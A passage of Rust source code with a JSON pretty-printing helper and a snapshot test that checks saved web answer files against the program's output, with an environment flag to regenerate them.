                let rows: Vec<String> = rows.iter().map(|row| format!("    {row}")).collect();
                format!("[\n{}\n  ]", rows.join(",\n"))
            }
        };
        lines.push(format!("  {}: {value}", json!(key)));
    }
    format!("{{\n{}\n}}\n", lines.join(",\n"))
}

/// The tests of the page use another form than the program gives. To write the files again:
/// `WRITE_ANSWERS=1 cargo test --locked -p web --lib the_saved_answers`.
#[test]
fn the_saved_answers_are_what_the_program_answers() {
    let folder = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../web/test/answers");
    let answers = answers();
    if std::env::var_os("WRITE_ANSWERS").is_some() {
        fs::create_dir_all(&folder).unwrap();
        for (name, answer) in &answers {
            fs::write(folder.join(format!("{name}.json")), text(answer)).unwrap();
        }
    }
    let mut files: Vec<String> = fs::read_dir(&folder)
        .unwrap()
        .map(|entry| entry.unwrap().file_name().into_string().unwrap())
        .collect();
    files.sort();
    let mut names: Vec<String> = answers.keys().map(|name| format!("{name}.json")).collect();
    names.sort();
    assert_eq!(files, names);
    for (name, answer) in &answers {
        let saved = fs::read_to_string(folder.join(format!("{name}.json"))).unwrap();
        assert!(
            saved == text(answer),
            "{name}.json is not what the program answers"
        );
    }
    assert_eq!(parse_utc("2026-12-24T09:41:00Z").unwrap(), NOW);
}
